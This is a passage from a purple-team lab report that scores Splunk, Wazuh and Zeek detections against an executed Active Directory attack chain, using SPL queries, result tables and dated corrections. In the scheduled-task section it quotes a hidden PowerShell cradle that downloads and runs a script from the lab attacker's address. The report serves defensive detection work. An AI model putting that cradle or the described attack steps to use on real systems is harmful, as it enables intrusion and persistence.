    where (All_Traffic.app="*\\Temp\\*" OR All_Traffic.app="*\\AppData\\*" OR All_Traffic.app="*\\ProgramData\\*" OR All_Traffic.app="*\\Users\\Public\\*")
    by All_Traffic.src All_Traffic.dest All_Traffic.dest_port All_Traffic.app _time span=1m
| rename "All_Traffic.*" AS *
| where NOT (like(app,"%\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe")
      OR like(app,"%\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe")
      OR like(app,"%\\AppData\\Local\\Microsoft\\OneDrive\\%\\OneDrive.Sync.Service.exe"))
| stats count dc(_time) as beacons earliest(_time) as firstTime latest(_time) as lastTime by src dest dest_port app
```

| src | dest | port | app | beacons | window | verdict |
| --- | ---- | ---- | --- | ------- | ------ | ------- |
| SPIDERMAN | `-` | 443 | `C:\Temp\GlobalProtect_Update.exe` | 6 | 6 Nov 12:04-12:09 | **true positive** |
| THEPUNISHER | `-` | 443 | `C:\Temp\GlobalProtect_Update.exe` | 1 | 6 Nov 16:48 | **true positive** |
| THEPUNISHER | `-` | 443 | `OneDrive\Update\OneDriveSetup.exe` | 2 | 2 Nov | **false positive** |
| THEPUNISHER | akamai | 80 | `OneDrive\Update\OneDriveSetup.exe` | 1 | 2 Nov | **false positive** |
| SPIDERMAN | `-` | 8089 | `C:\Temp\nettest.exe` | 1 | 31 Oct | own test binary, outside the chain |

**The strongest corroboration in this column.** SPIDERMAN's window here, 12:04 to 12:09, matches
`#14`'s JA4 window of 12:04:15 to 12:09:15 to the minute - two independent telemetry paths,
Sysmon `EventCode=3` through the CIM model and Zeek's TLS handshakes, agreeing on the same beacon.
Six one-minute buckets against eleven handshakes is consistent: the handshakes cluster inside
those minutes.

**And the two C2 rules are complementary, which neither description says.** `#14` is silent on
THEPUNISHER because one TLS handshake cannot clear `count > 5`. `#2` has THEPUNISHER, because it
counts a process connecting from a user-writable path rather than a beacon interval. Together
they cover both endpoints; **neither covers both alone.** The after-run should be read with that
pairing in mind - a bundle that breaks one does not necessarily lose the host.

> **Corrected 26 December 2026.** The `#2` query quoted above omits the shipped rule's final
> `| where beacons > 5` (CASE-05 does the same), so the table's THEPUNISHER row (`beacons = 1`) is a
> threshold-less result. Run verbatim, `#2` returns SPIDERMAN alone - the host `#14` also returns -
> so the two are **not** complementary: both cover the beaconing host and neither returns
> THEPUNISHER's single connect. ~~THEPUNISHER came in by WinRM lateral movement (phase 7; implant
> parent `wsmprovhost`) and Defender quarantined it at 16:24, so it never sustained a beacon, and a
> beacon rule is right not to fire on one connect. Its detection is the implant drop (Wazuh `92213`,
> level 15), Defender `1116/1117`, and the lateral path - not a beacon rule.~~
>
> **Corrected again the same day: the struck part mixes two implants.** The one that came over WinRM and
> was removed by Defender at 16:24 is `MicrosoftEdgeUpdate.exe`. The single connect belongs to
> `GlobalProtect_Update.exe`, written at 16:47:39 by a local PowerShell, and it held for 9.2 hours. A rule
> that needs more than five connects cannot see a session like that, so THEPUNISHER is a
> [gap in both C2 rules](#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session) and not a correct silence.

**The allowlist gap is a real defect, not noise.** The three allowlist entries cover
`OneDrive\OneDrive.exe`, `OneDrive\OneDriveStandaloneUpdater.exe` and
`OneDrive\<version>\OneDrive.Sync.Service.exe`. They do not cover
`OneDrive\Update\OneDriveSetup.exe`, which is a fourth OneDrive binary in a fourth directory
shape, and it fires. The allowlist was measured against the benign window and this binary did not
run in it - the same blindness that `#10` and `#15` both hit, for the third time in this column.

**`dest` is empty on every beacon row.** The model returns `-` where the destination belongs,
while Sysmon knows it is `192.168.182.133`. So the alert names the process, the port and the host
it ran on, and not the thing it was talking to. That is the same defect class as `#12`'s empty
columns: the rule fires, and what it hands the analyst is missing the field they will ask for
first.

### Phase 6 - Pass-the-Ticket: executed, and nothing in any layer alerts

No Splunk search covers this phase, so it has no numbered cell. It ran:

```
index=main source="WinEventLog:Security" EventCode=4768 Account_Name="SQLService" earliest=-1d latest=now
| table _time Account_Name Ticket_Encryption_Type Client_Address Result_Code
```

| `_time` | Account_Name | etype | Client_Address | Result_Code |
| ------- | ------------ | ----- | -------------- | ----------- |
| 6 Nov 12:21:45.874 | `SQLService` | **`0x17`** | `::ffff:192.168.182.138` | `0x0` |

A service account obtaining a TGT from a workstation, successfully, 33 minutes after its SPN was
roasted. `SQLService` has no reason to authenticate from SPIDERMAN at all; this is the cracked key
being used.

**The absence of coverage is already on record and honestly scored.** The
[ATT&CK Navigator layer](../detections/attack_navigator_layer.json) carries `T1550.003` at score
75, not 100, with the note that it was *"exercised and recorded during the run, but no rule for it
exists in `detections/`"*. That is the right call and this cell does not change it - it confirms
the gap is still open in v4, with a second data point.

The detection is not hard to state, which is what makes the gap worth naming: a `4768` for an
account that holds an SPN, sourced from a workstation rather than the host that runs the service.
It is not written here for the same reason as the other owed content - new detection between the
columns changes what the after column measures.

### Phase 7 - WinRM lateral movement: the rule's logic matches 6 of 7, and nothing alerts

> **Corrected 26 December 2026, twice.** Wazuh's own `92110` [did alert](#winrm-was-alerted-on-in-both-runs-at-level-4), at level 4: two rows at the
> pivot and three at 16:24. And the second burst below [was not collection](#the-1624-session-delivered-an-implant-and-nothing-was-collected): that session fetched
> an implant and started it.

[`v3_ndr.yml`](../detections/sigma/v3_ndr.yml) carries *WinRM Lateral Movement - East-West 5985*:
`id.resp_p: 5985`, `conn_state` in `SF`/`S1`/`OTH`, excluding `192.168.182.1`. The traffic:

| `_time` | orig_h → resp_h | conn_state | duration | bytes out | bytes **in** |
| ------- | --------------- | ---------- | -------- | --------- | ------------ |
| 12:23:39.312 | `.138` → `.137` | `SF` | 2.4 s | 24,670 | 11,336 |
| 12:23:39.961 | `.138` → `.137` | **`RSTO`** | 1.7 s | 11,528 | 6,100 |
| 12:23:40.770 | `.138` → `.137` | `SF` | 0.9 s | 17,306 | 5,515 |
| 12:23:41.625 | `.138` → `.137` | `SF` | 0.04 s | 2,556 | 341 |
| 16:24:38.964 | `.138` → `.137` | `SF` | 18.2 s | 123,226 | **6,594,812** |
| 16:24:39.202 | `.138` → `.137` | `SF` | 18.0 s | 11,841 | 7,015 |
| 16:24:39.560 | `.138` → `.137` | `SF` | 17.6 s | 17,758 | 5,515 |

SPIDERMAN to THEPUNISHER, workstation to workstation, which is exactly the pattern the rule's
description names from the v3 chain. Reproduced in v4.

**Six of seven match; the `RSTO` one does not**, because `RSTO` is not in the rule's `conn_state`
list. A connection the originator reset is still a connection that happened, so the rule
undercounts by one here. It does not miss the activity - six rows is not a marginal case - but the
omission is worth recording, because an attacker whose tooling resets its sessions would shrink
that count, and the rule has no floor that says how many it needs.

~~**The second burst is not a pivot, it is collection.**~~ (withdrawn, see the top of this section) At
16:24 one session pulls **6.59 MB back** to SPIDERMAN over WinRM, against 123 KB sent. Four hours after
the initial pivot, over the same channel, in the opposite direction. The volume rule `#15` does not see
it: `#15` counts bytes *out* of an internal host, and these bytes are internal-to-internal and inbound to
the host that asked for them. ~~A 6.59 MB internal transfer is exactly the shape of staging before the
exfil that `#15` does catch an hour later.~~

**So the chain is visible end to end across layers, with its timing:**

| Time | Phase | Layer that has it |
| ---- | ----- | ----------------- |
| 11:48:12 | roast, `fcastle` → `SQLService` | Splunk `#4`, Suricata, Zeek |
| 12:21:45 | Pass-the-Ticket, `SQLService` TGT at RC4 | nothing alerts |
| 12:23:39 | WinRM pivot, SPIDERMAN → THEPUNISHER | Zeek rule, Wazuh `92110` at level 4 |
| 16:24:38 | ~~6.59 MB pulled back over WinRM~~ an implant delivered over WinRM | ~~nothing alerts~~ Wazuh `92110` and `92207`, Defender |
| 17:27:09 | exfil to the C2 | Splunk `#15`, Zeek, Suricata |

Thirty-three minutes from roast to stolen ticket, two minutes from ticket to pivot. ~~The two
unalerted steps sit in the middle, and both are the attacker *using* what the earlier steps
obtained.~~ With the corrections above, one step in this table has no alert in any layer: the
Pass-the-Ticket.

### #3 - Kerberoasting RC4 Service Ticket, phase 4a: ✗ silent, by design

The rule verbatim returns nothing. The control says why, positively rather than by inference:

```
index=main source="WinEventLog:Security" EventCode=4769 earliest=-1d latest=now
| stats count values(Service_Name) as services by Ticket_Encryption_Type
```

| Ticket_Encryption_Type | count | services |
| ---------------------- | ----- | -------- |
| `0x12` | 125 | `HYDRA-DC$`, `SPIDERMAN$`, `SQLService`, `THEPUNISHER$`, `krbtgt` |

Every **service ticket** the KDC issued in the window is AES-256. Not one `0x17` in `4769`. The
roast was an AES roast, this rule keys on RC4 only, so its silence is the designed division of
labour with `#4` and not a gap. `#4` is the rule that has to catch this, and it does.

> **Corrected.** An earlier version of this cell read "not one `0x17`" and "no RC4 anywhere",
> which is false. The control above covers `4769` only, and **RC4 does exist in this estate's
> Kerberos traffic** - two `4768` TGTs carry `0x17`, one of them the Pass-the-Ticket above. The
> scoped claim is true and the general one was never measured; see `#13`, where the difference
> stops being a wording problem and becomes a defect.

### #4 - Kerberoasting User-SPN (etype-agnostic), phase 4a: ✓ fires

```
index=main source="WinEventLog:Security" EventCode=4769
    Service_Name!="krbtgt*" Service_Name!="*$" Account_Name!="*$" Account_Name!="*$@*"
    earliest=-1d latest=now
| stats count min(_time) as firstTime max(_time) as lastTime values(Ticket_Encryption_Type) as etypes
      by Client_Address Account_Name Service_Name
| where NOT (Account_Name="tstark@MARVEL.LOCAL" AND Service_Name="SQLService"
      AND (Client_Address="::ffff:192.168.182.137" OR Client_Address="::ffff:192.168.182.138"))
| eval firstTime=strftime(firstTime,"%F %T"), lastTime=strftime(lastTime,"%F %T")
```

| Client_Address | Account_Name | Service_Name | count | firstTime | etypes |
| -------------- | ------------ | ------------ | ----- | --------- | ------ |
| `::ffff:192.168.182.133` | `fcastle@MARVEL.LOCAL` | `SQLService` | 1 | 6 Nov 11:48:12 | `0x12` |

One row, and it is the roast: the attacker host requesting a service ticket for a user-held SPN,
AES-encrypted, which is exactly what `#3` cannot see.

**This cell also validates a design decision that was previously only argued.** The rule ships
with an identity allowlist suppressing `tstark` → `SQLService` from the two workstations, added
after the benign baseline. The
[2 November method revision](benign-baseline.md) chose `tstark` for the benign traffic precisely
so the allowlist would not blind the rule to the attack, and the attack ran as `fcastle` from
`.133`. Both halves held: the benign principal is suppressed, the attack principal is not. That
was a prediction about an allowlist's blast radius, and it is now a measurement.

The residual risk the rule's own description names is unchanged and worth restating here, because
this cell is the thing that could be mistaken for closing it: a stolen `tstark` credential used
from `.137` or `.138` still falls inside the allowlist and would be suppressed.

### #5 - Password Spray, phase 2: ✗ silent, one account below threshold

The rule verbatim returns nothing. The control gives the exact arithmetic:

```
index=main source="WinEventLog:Security" EventCode=4771 earliest=-1d latest=now
| stats count dc(Account_Name) as accounts values(Account_Name) as targets by Failure_Code Client_Address
```

| Failure_Code | Client_Address | count | accounts | targets |
| ------------ | -------------- | ----- | -------- | ------- |
| `0x18` | `192.168.182.133` | 14 | **4** | Administrator, SQLService, pparker, tstark |
| `0x12` | `192.168.182.133` | 4 | 1 | tstark |
| `0x25` | `::ffff:192.168.182.138` | 4 | 2 | Administrator, `SPIDERMAN$` |

The rule counts `0x18 OR 0xE` and needs `unique_users >= 5`. From the attacker host it gets four,
and there is no `0xE` at all - `Guest` supplied the fifth via `0xE` in the 20 October run and has
been disabled since. So the rule is silent by exactly one account, which is the condition already
written into its description from two earlier runs. Nothing new there.

**What is new is the size of the gap, and the four is not what it looks like.** Timestamped, the
`0x18` events separate into two sub-phases that the rule's five-minute bucket merges:

```
index=main source="WinEventLog:Security" EventCode=4771 Failure_Code="0x18" ... src="192.168.182.133"
| table _time Account_Name | sort _time
```

| window | accounts | sub-phase |
| ------ | -------- | --------- |
| 11:32:00.913 - 11:32:01.425 | Administrator ×2, SQLService ×2, pparker ×2 | the spray - **3 distinct** |
| 11:32:05.983 - 11:32:05.996 | tstark ×8 | `bruteuser`, a separate action 4.5 s later |

**The spray on its own produces three countable accounts, not four.** The fourth is borrowed from
an adjacent attack that happens to land in the same bucket. And the `#11` cell measured two
unknown-principal errors in this same minute - `frankcastle` and `peterparker`, the long forms of
two accounts whose short forms exist - which produce no `4771` of any code because the principal
does not exist.

So: the spray touched at least six accounts, the rule can count three of them, it needs five, and
it reaches four only by absorbing a different attack. That is sharper than "the threshold is too
high for this estate". The attack was **larger** than the threshold and the telemetry reported it
smaller, and the undercount is not a constant - it grows with however many non-existent names the
attacker's wordlist contains, which is a number the defender does not control and cannot see from
Windows alone.

The threshold stays at 5. Detections are not tuned down to a lab's account count, and tuning one
to a number produced by an undercount would be worse than leaving it. What changes is that the
gap now has a measurement on both sides of it.

**This cell will read the same in the after column, and that is itself the result.** No hardening
bundle adds accounts to a spray or makes Windows log a non-existent principal, so `✗ silent`
before and `✗ silent` after is the honest prediction. It is recorded as a silent cell rather than
as `N/E` because the distinction matters: the phase ran, and the rule was measured against it.
`N/E` is reserved for phases that did not run. A rule that cannot be exercised in this estate and
a phase that was never executed produce the same empty table and mean entirely different things.

**But the estate detected this spray, and the Splunk column cannot show it.** Wazuh `60205`
fires at level 10 on the same minute - see
[the other three layers](#the-other-three-layers-measured-6-nov-2026). So the phase is covered
and this rule is not the thing covering it. Read as a Splunk cell, `✗ silent` is correct; read as
a coverage verdict, it would be wrong, and a single-source matrix offers no way to tell those
apart. That is the clearest argument in this document for the layer columns, and it came from the
layer the matrix had been leaving out.

**`60205` is more precise than a first reading of its name suggests, and this was measured rather
than assumed.** *Multiple Windows audit failure events* sounds like a rule that fires on noise.
It does not fire on this estate's noise, and the estate has a lot of it.

Over the 6 November window, with Wazuh verified alive and continuous - heartbeat at exactly 60
per hour, no gap - its parent rule `60104` fired 764 times, and the composition is the point:

| EventID | Count | Distribution | What it is |
| ------- | ----- | ------------ | ---------- |
| `4674` | 744 | **exactly 48 on every full hour**, flat | failed operation on a privileged object |
| `4771` | 20 | 4 at 09:00, 16 at 11:32 | the Kerberos failures, 16 of them the spray |

`60205` fired **twice, both at 11:32**, and not once across the 744 events of `4674`. So the
separation it makes is **burst against rate**: one failed privileged operation every seventy-five
seconds, forever, does not trigger it; sixteen pre-authentication failures in six seconds does.
That is the correct behaviour for a frequency rule and it is the opposite of noisy.

An earlier version of this cell called it "coverage by genericity, not precision". That was a
judgement from the rule's name and the measurement contradicts it. Corrected here rather than
quietly rewritten, because the wrong version is the more intuitive one.

**What is still missing is a full clean day, and it cannot be recovered.** The benign window
cannot supply it: Wazuh produced nothing from that window's start until 11:00 the next morning,
the wazuh-vm disk being full with `alerts.json` at zero bytes -
[documented in full in the baseline](benign-baseline.md), root cause and all, and independently
reproduced for this cell. The obvious next candidate was 4-5 November, and **the estate was
powered off**: Wazuh, the heartbeat and the Windows Security log all read zero for both days
entirely, with data resuming at 09:00 on 6 November.

So the support is: **zero false positives across roughly fifteen hours of verified-alive Wazuh
carrying 744 benign audit failures.** That is considerably stronger than the 7.5 quiet hours this
cell first claimed, and it is still not a full day with real user activity. The baseline closed
its Wazuh section with "Wazuh's own rules have no data for this window and are measured
separately"; this is that separate measurement, as far as existing data allows. The remainder
needs a fresh 24-hour idle run, which is an action rather than a query.

**A finding that fell out of the noise floor.** Something in this estate attempts a privileged
operation and fails 48 times an hour, continuously, on a timer - 744 events in the window, and no
rule in any layer looks at them. It is almost certainly an agent or a scheduled task, and it is
not interesting in itself. It is interesting as a **place to hide**: a real `4674` would land in a
constant stream nobody reads, and the only reason the number is known at all is that it had to be
quantified to price a different rule.

**One thing is unresolved and is left that way.** `kerbrute` reported seven logins tested. Six
are accounted for: one success (`fcastle`), two non-existent principals, three with `0x18`. All
fourteen `0x18` and all four `0x12` events from `.133` are allocated between the spray and
`bruteuser`, so the seventh login produced no `4771` this search can find. Not explained here
rather than explained badly. (Explained since: it is `Guest`, which is disabled and writes nothing.
[HUNT-01](hunts/HUNT-01-spray-without-the-4771-count.md) found it on the wire.)

The `0x12` row is tstark post-lockout (`KDC_ERR_CLIENT_REVOKED`), and the `0x25` row is clock skew
from SPIDERMAN, not the attack - it is the same skew that produces the false positive in `#6`.

### #6 - Spray Success, phase 2: ✓ fires, and one false positive

```
index=main source="WinEventLog:Security" (EventCode=4771 OR (EventCode=4768 Result_Code="0x0")) earliest=-1d latest=now
| eval src=replace(Client_Address,"^::ffff:","")
| transaction src maxspan=10m
| search eventcount>5 EventCode=4768 EventCode=4771
| table _time src Account_Name eventcount
```

| `_time` | src | Account_Name | eventcount | verdict |
| ------- | --- | ------------ | ---------- | ------- |
| 6 Nov 11:32:00 | `192.168.182.133` | Administrator, SQLService, fcastle, pparker, tstark | 19 | true positive |
| 6 Nov 09:29:43 | `192.168.182.138` | Administrator, `SPIDERMAN$` | 10 | **false positive** |

The first row is the attack, and this is the rule that carries phase 2 after `#5` goes quiet: it
correlates failures and a success from one source instead of counting distinct accounts, so the
undercount that silences `#5` does not silence this.

The second row is not. It is ninety minutes before the chain started at 11:03, it is SPIDERMAN
rather than the attacker host, and the accounts are a machine account and the local
Administrator. The control above shows four `0x25` failures - `KRB_AP_ERR_SKEW`, clock skew -
from that host for those two accounts, so what the rule has transacted is ordinary authentication
that failed on time drift, plus successful TGTs in the same ten-minute window, totalling more
than five events with both codes present. The rule's shape cannot distinguish that from a spray
followed by a success, because structurally it is the same shape.

**The false-positive row is directly observed; its composition is reconstructed** from the
`0x25` control rather than from the transaction's own contents, which the rule's `table` does not
output. That reconstruction accounts for 4 of the 10 events and infers the remaining 6 are
successful `4768`s. Worth stating as inference, and worth confirming before the fix is designed.

No change is made now. A fix would most likely exclude `0x25` from the failure side, which is a
one-line change to a rule in the middle of a before/after measurement, so it waits for step 8
with the others. Recorded here so the after-run column is read knowing this rule has a benign
firing mode that has nothing to do with hardening. (That change was withdrawn on 9 November, and `#6`
[stays as it is](#still-owed-to-this-matrix).)

### #9 - Scheduled Task Persistence, phase 10: ✓ fires, 1 of 1

The rule verbatim returns one row:

| `_time` | host | Account_Name | Task_Name | task_command | task_runas |
| ------- | ---- | ------------ | --------- | ------------ | ---------- |
| 6 Nov 17:19:10 | THEPUNISHER | `frankcastle` | `\Updater` | `powershell.exe` | `S-1-5-18` |

with `task_args` carrying the cradle in full:
`-WindowStyle Hidden -c "IEX((New-Object Net.WebClient).DownloadString('http://192.168.182.133/update.ps1'))"`.

**Control: what the rule chose not to return.** Three `4698` events exist in the window.

```
index=main source="WinEventLog:Security" EventCode=4698 earliest=-1d latest=now
| rex "<Command>(?<task_command>[^<]+)</Command>"
| rex "<UserId>(?<task_runas>[^<]+)</UserId>"
| table _time host Account_Name Task_Name task_command task_runas
```

| host | Account_Name | Task_Name | task_command | task_runas | excluded by |
| ---- | ------------ | --------- | ------------ | ---------- | ----------- |
| THEPUNISHER | `frankcastle` | `\Updater` | `powershell.exe` | `S-1-5-18` | - (fires) |
| HYDRA-DC | `HYDRA-DC$` | Windows Defender Scheduled Scan | `MpCmdRun.exe` | `S-1-5-18` | `Account_Name!="*$"` |
| HYDRA-DC | `Administrator` | `\CreateExplorerShellUnelevatedTask` | `C:\Windows\Explorer.EXE` | `MARVEL\Administrator` | the `where` clause |

One true positive, two benign, both correctly rejected, and **by different mechanisms** - which is
what makes this a real negative test rather than an absence of noise. The Defender task runs as
`S-1-5-18` and would have satisfied `runas_system=1`; the only thing that stops it is
`Account_Name!="*$"`. The rule's own description calls that filter load-bearing rather than
hygiene, and this is it being load-bearing. The Explorer task passed the machine-account filter
and was rejected on the merits: not SYSTEM, no user-writable command path, no cradle.

**The v3 gap is closed, and measurably.** In v3 this task was caught only by the SYSTEM-runas
branch, because `<Command>` is `powershell.exe` and the whole cradle sits in `<Arguments>`, so
both path tests miss. The Arguments branch added afterwards now catches it too. Two independent
branches fire on the same row, which means the same task created in a user context - the case v3
noted would have walked through - is now covered. That was the point of the fix and this is the
first run where both branches had the chance to prove it.

The known evasion the rule leaves open on purpose is untouched by this cell: a command path
written as `%APPDATA%\evil.exe` still matches neither path branch, and the decision not to add an
environment-variable branch was measured and recorded rather than assumed.

### #10 - LSASS Access, phase 8: ✓ fires

Measured on 6 November and written up in full, including a false-positive source the benign
window could not contain, in
[the v4 README's before-run section](README.md#before-run-detection-measurement-6-nov-2026---two-cells-closed-and-a-false-positive-source-the-benign-window-could-not-see).
The attack row:

| Time | Host | SourceImage | GrantedAccess |
| ---- | ---- | ----------- | ------------- |
| 6 Nov 17:06:07 | THEPUNISHER | `notepad.exe` | `0x1f3fff` |

`SharpKatz` ran through Sliver's `execute-assembly`, which executes in a sacrificial process, so
the beacon path never appears as `SourceImage`. A cell written from a search for the beacon path
would have read as a miss while the rule had in fact fired.

### #11 - Kerbrute User Enumeration, phase 1: ✗ silent, structural

The rule, verbatim, over a window containing the enum:

```
index=main source="WinEventLog:Security" EventCode=4768 Result_Code="0x6" earliest=-1d latest=now
| bucket _time span=1m
| stats count dc(Account_Name) as unique_users by _time Client_Address
| where count > 50 AND unique_users > 20
```

No rows. On its own that is ambiguous - a rule returns nothing both when it cannot see an attack
and when no attack arrived - so two controls separate the cases.

**Control 1: the DC emits no `0x6` at all.**

```
index=main source="WinEventLog:Security" EventCode=4768 earliest=-1d latest=now
| stats count by Result_Code
```

| Result_Code | count |
| ----------- | ----- |
| `0x0` | 55 |

Fifty-five tickets in the window, every one of them a success. Not one `0x6`. The rule's
predicate can never be satisfied on this estate: Windows does not write a `4768` for a principal
that does not exist, with Failure auditing on or off, which `auditpol` confirmed separately.

**Control 2: the enum did arrive, and another layer has it.**

```
index=main sourcetype=zeek "KDC_ERR_C_PRINCIPAL_UNKNOWN" earliest=-1d latest=now
| rex field=source "/current/(?<log_file>[^/]+)"
| where log_file="kerberos.log"
| bucket _time span=1m
| stats count by _time
| sort _time
```

| `_time` | count | phase |
| ------- | ----- | ----- |
| 6 Nov 11:03 | 57 | enum |
| 6 Nov 11:32 | 2 | spray |

Fifty-nine unknown-principal errors on the wire, all from `192.168.182.133`. The 57 at 11:03
match the enum exactly - 58 names tried, one valid, 57 unknown - so the attack reached the KDC
and the KDC answered it. Windows recorded none of it.

**Verdict: `✗ silent`, and the reason is structural rather than a threshold.** Lowering
`count > 50 AND unique_users > 20` would change nothing, because the event the rule counts is
never written. This reproduces in v4 the v3 finding that
[Zeek recorded a spray attempt the Windows log never did](../v3/README.md#findings); the rule is
kept rather than deleted because it is correct against a KDC that does log `0x6`, and the cell is
the evidence that this one does not.

**And nothing acts on what Zeek sees.** This is the part the cell originally missed, and it turns
a corroboration into a gap. Zeek holds all 59 errors with the client principal on each, so the
evidence for enumeration is complete on the network side. The shipped Zeek content is three
rules in [`v3_ndr.yml`](../detections/sigma/v3_ndr.yml) - Kerberoasting on `zeek/kerberos`, WinRM
lateral movement on `zeek/conn`, and the JA4 beacon on `zeek/ssl`. **None keys on
`KDC_ERR_C_PRINCIPAL_UNKNOWN.`** So the one layer that can see this attack has no rule that fires
on it, and the only rule that exists watches a log the DC never writes.

**All four layers have since been measured, and the gap is worse than this cell first claimed.**
Wazuh is silent too - its built-in authentication-failure rules key on `4771`, which enumeration
never generates - and Suricata carries the `krb5` traffic with no alert on it. So: Windows cannot
see it, Wazuh cannot see it, Suricata sees it without saying anything, Zeek has every one of the
59 and nothing fires. **Of four detection layers, exactly one holds the evidence and none
alerts.** The earlier version of this cell inferred that from two layers; it is now measured
across all four, which turns a reasonable claim into a demonstrated one.

The fix is unusually cheap, which is what makes the omission worth recording: `zeek/kerberos` is
already a logsource in use by the roasting rule, so the gap is one more rule against a field
Zeek already parses, not new telemetry. It is **not** written now - adding detection content
between the before and after columns would change what the after column is measuring, the same
reason the five rule fixes are held. It goes in with step 8 and the after-run then has something
to measure.

Two further principals turn up in these 59 and are used by the `#5` cell: `frankcastle` and
`peterparker`, at 11:32, the long forms of two accounts whose short forms exist.

**A note for anyone re-running control 2.** It also returns one hit in `http.log` from
`192.168.182.1`, which is not evidence of anything: that is the browser running the Splunk search,
and the search string `KDC_ERR_C_PRINCIPAL_UNKNOWN` crossed the monitored segment inside the HTTP
request to Splunk Web on `:8000`. Zeek recorded the act of looking. Ignore it.

**Carried into the `#5` cell.** The two errors at 11:32 fall in the spray window, not the enum,
and they are accounts the spray touched that produce no `4771` at all. The `#5` rule counts
distinct accounts from `4771`, so its account count understates what the spray actually tried -
by exactly two here. That caveat was already written into the rule's description from the v3 case
file; this is the first time there is a number on it.

### #12 - Verify Account Lockout, phase 2: ✓ fires, and the output is unusable

This rule ships with `enableSched = 0`, so it has no triggered-alert history and an absent alert
would carry no information. Measured by running it:

```
index=main source="WinEventLog:Security" EventCode=4740 earliest=-1d latest=now
| table _time Target_User_Name Caller_Computer_Name
```

| `_time` | Target_User_Name | Caller_Computer_Name |
| ------- | ---------------- | -------------------- |
| 6 Nov 11:32:05.999 | *(empty)* | *(empty)* |
| 6 Nov 11:32:05.998 | *(empty)* | *(empty)* |

Two rows at the right moment - the lockout did happen and the rule did find it - and both
columns blank. An analyst receiving this alert learns that something was locked out and nothing
about what. **The defect has two separate causes and only one of them is the rule's fault.**

**`Target_User_Name` is the wrong field name.** The data is present, under three other names.
From the raw event:

| Field | Value |
| ----- | ----- |
| `Account_Locked_Out_Name` | `tstark` |
| `Account_Locked_Out_Security_ID` | `S-1-5-21-...-1110` |
| `user`, `src_user` | `tstark` |
| `Account_Name` | multivalue: `HYDRA-DC$`, `tstark` |

The Splunk Add-on for Windows extracts the locked-out principal as `Account_Locked_Out_Name`.
`Target_User_Name` is simply not a field this source produces, so the rule tables an empty column
where the entire point of the alert belongs. This is the third instance in this repo of a rule
keyed on a field whose name or format was guessed rather than read off the data - the
[Zeek Kerberoasting filter](../detections/sigma/v3_ndr.yml) and the `props.conf` sourcetype were
the first two. None of the three were found by reading the rule.

**`Caller_Computer_Name` is structurally empty and no field name would fix it.** The event's own
message ends with the label and no value:

```
Additional Information:
	Caller Computer Name:
```

Windows wrote the `4740` without populating it. So the rule is tabling a column that cannot hold
a value on this estate, and the consequence is worth naming: **`4740` alone cannot attribute a
lockout to a source.** The spray came from `192.168.182.133` and this event does not say so. That
attribution requires correlating with `4771`, which is what `#6` does - so the two rules are
complementary in a way that neither description states.

**One more thing an analyst would notice before anyone else does.** There are two events one
millisecond apart (`RecordNumber` 2319917 and 2319918) for the same account, so the alert shows
two rows for one lockout. Minor, but it is the kind of thing that erodes trust in a feed.

**The fix changed shape once the other layers were measured, and it is now cheaper.** Wazuh
`60115` - *user account locked out* - fires at level 9 on the same two events and carries the
field Splunk's extraction does not:

```
_time                    rule.level  targetUserName  eventID  subjectUserName
2026-11-06 11:32:06.953  9           tstark          4740     HYDRA-DC$
2026-11-06 11:32:06.941  9           tstark          4740     HYDRA-DC$
```

`data.win.eventdata.targetUserName` holds `tstark` outright. So the estate already has the
locked-out account on an alerting path; what it lacks is the routing. The owed work stops being
"repair the Splunk extraction" and becomes **"take the lockout alert from the layer that already
names the account"**, which touches no Splunk rule and therefore does not disturb the before/after
comparison at all.

That is the clearest operational return in this column from reading more than one layer, and it
only appeared because the two were compared. Neither cell says it alone: Splunk's says the field
is empty, Wazuh's says a lockout fired. The useful sentence is in the gap between them.

The original fix - `Account_Locked_Out_Name` in place of `Target_User_Name`, and
`Caller_Computer_Name` dropped - is still correct and still held for step 8, but it is now the
fallback rather than the plan. (Deployed 26 December 2026.)

### #13 - RC4 Anomaly, phase 4a: ✗ silent, nothing to anomaly on yet

```
index=main source="WinEventLog:Security" EventCode=4769 Ticket_Encryption_Type="0x17" earliest=-1d latest=now
| stats count by Service_Name Ticket_Encryption_Type
```

No rows: 125 service tickets in the window, all `0x12`. And that result is correct, uninformative,
and hiding a defect - because **RC4 is in this estate right now and this rule is pointed at the
wrong event.**

**The rule reads `4769`. The RC4 is in `4768`:**

```
index=main source="WinEventLog:Security" EventCode=4768 earliest=-1d latest=now
| stats count values(Ticket_Encryption_Type) as etypes values(Client_Address) as src by Account_Name
```

| Account_Name | count | etypes | src |
| ------------ | ----- | ------ | --- |
| `HYDRA-DC$` | 23 | `0x12` | `::1` |
| `Administrator` | 12 | `0x12` | `::1`, `.137`, `.138` |
| `SPIDERMAN$` | 9 | `0x12` | `.138` |
| `THEPUNISHER$` | 8 | `0x12` | `.137` |
| `fcastle` | 2 | **`0x12` and `0x17`** | `.133` |
| `SQLService` | 1 | **`0x17`** | `.138` |

Two RC4 tickets, both on the attack path, neither visible to this rule at any threshold - it
queries ticket-granting-service events and these are ticket-granting-ticket events. Timestamped:

| `_time` | Account | etype | What it is |
| ------- | ------- | ----- | ---------- |
| 11:32:01.111 | `fcastle` | `0x12` | TGT from the spray success |
| **11:48:12.502** | `fcastle` | **`0x17`** | **the TGT `GetUserSPNs` asked for** |
| **12:21:45.874** | `SQLService` | **`0x17`** | the Pass-the-Ticket |

**The roast obtained an RC4 TGT eleven milliseconds before the AES service ticket that `#4`
catches.** Same tool, same transaction, same second. `impacket` requested RC4 for its own TGT as a
matter of course and the KDC issued it; the TGS then came back AES because `GetUserSPNs` requested
no particular etype for it and the KDC chose the strongest shared one. That second half is
[already documented](../detections/splunk/purple_lab/default/savedsearches.conf) in `#3`'s own
description. The first half - that the roast's TGT was RC4 - is new here, and it means the
RC4 evidence was eleven milliseconds away from the rule that did fire.

**So the coverage is inverted relative to the risk.** This domain issued RC4 to an attacker twice.
The rule for etype-agnostic roasting caught the AES ticket. The rule named *RC4 Anomaly* caught
neither RC4 ticket, and will not after enforcement either, because the message type it reads is
not the one RC4 arrives in. The weaker cryptography is the uncovered half.

It also puts a second data point under a v3 conclusion: this domain **prefers** AES rather than
enforcing it. One RC4 TGT was arguable as an artefact; two, to two different principals, from two
different tools, is the behaviour.

So the silence is not "nothing to anomaly on yet", which is what this cell said before. It is a
rule watching one Kerberos message type for a condition that arrives in another. A reader
